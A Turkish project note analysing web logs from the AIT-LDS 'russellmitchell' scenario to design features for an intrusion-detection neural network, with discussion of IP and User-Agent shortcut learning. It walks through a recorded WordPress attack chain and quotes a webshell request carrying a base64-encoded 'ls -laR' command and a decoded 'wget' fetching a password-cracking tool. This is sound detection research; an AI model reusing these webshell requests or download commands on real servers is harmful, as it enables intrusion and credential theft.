# 02 — Web loglarını tanıyalım (AIT-LDS, russellmitchell)

## Veriyi nasıl aldık?

Senaryonun zip'i 6.6 GB. Zip dosyaları içlerindeki dosyaların listesini en sona yazar. HTTP `Range` başlığıyla sadece o listeyi (2.2 MB), sonra da sadece ihtiyacımız olan dosyaları (~6 MB) indirdik. Bkz. `scripts/remote_zip.py`, `scripts/download_ait.py`.

## Bir web logu satırı nasıl okunur?

```
10.143.2.91 - - [24/Jan/2022:07:34:57 +0000] "GET / HTTP/1.1" 200 6203 "-" "Mozilla/5.0 ... Firefox/86.0"
│                │                            │    │          │   │     │    └─ User-Agent: isteği yapan program
│                │                            │    │          │   │     └─ Referer: hangi sayfadan gelindi
│                │                            │    │          │   └─ yanıt boyutu (bayt)
│                │                            │    │          └─ durum kodu (200 OK, 404 bulunamadı...)
│                │                            │    └─ istenen yol
│                │                            └─ HTTP metodu
│                └─ zaman
└─ istemci IP'si
```

Buna "Apache combined log format" deniyor.

## Elimizdeki dosyalar

| Dosya | Tarih | Satır | Saldırı |
|---|---|---|---|
| `access.log.4` | 21–22 Ocak | 1.120 | 0 |
| `access.log.3` | 22 Ocak | 933 | 0 |
| `access.log.2` | 23–24 Ocak | 8.530 | **7.695 (%90)** |
| `access.log.1` | 24 Ocak | 601 | 0 |

Toplam ~3.500 normal, ~7.700 saldırı satırı. Dikkat: burada **saldırı çoğunlukta**, çünkü tarama araçları saniyede onlarca istek atar.

## Saldırı adım adım (hepsi 24 Ocak 03:57–04:37)

1. **service_scan** — nmap ile port ve servis taraması. `"GET / HTTP/1.0" ... "-" "-"`: User-Agent bile yok.
2. **dirb** (4.462 satır) — sözlükten yol tahmin etme: `/links`, `/admin`, `/backup`... Çoğu **404** döner.
3. **wpscan** (3.186 satır) — WordPress eklenti ve tema açıklarını arar. User-Agent'ı kendini ele veriyor: `WPScan v3.8.20`.
4. **webshell_upload** (3 satır) — wpDiscuz eklentisindeki açıkla (CVE-2020-24186) sunucuya bir PHP dosyası yüklenir.
5. **webshell_cmd** (32 satır) — yüklenen PHP dosyası üzerinden komut çalıştırma. Komutlar base64 ile gizlenmiş:
   ```
   /wp-content/uploads/2022/01/ekmkimzkps-1642996700.9285.php?wp_meta=WyJscyIsICItbGFSIiwgIi92YXIvd3d3Il0=
   → base64 çözülünce: ["ls", "-laR", "/var/www"]
   → başka bir istekte:   ["wget", "https://github.com/ait-aecid/wphashcrack/..."]   (şifre kırma aracını indiriyor)
   ```
6. Sonra **auth.log**'a geçiyoruz: `www-data` → `su jhall` → `sudo` ile root (bkz. not 03 ve kapsam raporu).

`/uploads/` klasörü resim yüklemek içindir; oradan **PHP çalıştırılması** başlı başına alarm işaretidir.

## ⚠️ İki tuzak: modelin "kopya çekmesi"

**1. IP adresi.** Saldırganın IP'si `172.19.131.174`, ama aynı IP'den **327 normal istek** de var. Muhtemelen dışarıdan gelen tüm trafik güvenlik duvarından geçtiği için aynı IP ile görünüyor (NAT). IP'yi özellik olarak verirsek model "bu IP = saldırı" diye ezberler. Bu test verisinde iyi sonuç verir ama gerçek dünyada işe yaramaz. Buna **shortcut learning** ya da **veri sızıntısı (data leakage)** denir. → IP'yi özellik olarak **kullanmayacağız**; sadece istekleri gruplamak (oturum) için kullanabiliriz.

**2. User-Agent.** `WPScan v3.8.20` yazan bir istek için ANN'e gerek yok; basit bir kural yeter. Saldırgan User-Agent'ı değiştirebilir de. → İki deney yapacağız: User-Agent'lı ve User-Agent'sız. Model User-Agent olmadan da yakalayabiliyorsa gerçekten bir şey öğrenmiş demektir.

## Özellik fikirleri (istek başına)

- Durum kodu (404 oranı taramada çok yüksek)
- Yol uzunluğu, derinliği, uzantısı (`.php`)
- Sorgu parametresi var mı, uzunluğu ne, base64'e benziyor mu (entropi)
- `/wp-content/uploads/` altında `.php` isteniyor mu
- HTTP metodu (`HEAD` normal kullanıcıda nadir)
- Yanıt boyutu (webshell'in `ls -laR` çıktısı 570 KB!)

## Özellik fikirleri (oturum / zaman penceresi başına)

- Dakikadaki istek sayısı (insan ~birkaç, tarayıcı araçları yüzlerce)
- Farklı yol sayısı, 404 oranı
- Statik dosya (css, js, resim) oranı. Gerçek tarayıcı sayfayla birlikte bunları da ister, tarama araçları istemez.

## Açık konular

- 14 satır regex'imizle parse edilemedi; incelenecek.
- Daha fazla saldırı çeşitliliği için diğer senaryolar da indirilebilir (`download_ait.py fox santos`). Her biri sadece birkaç MB tutar.
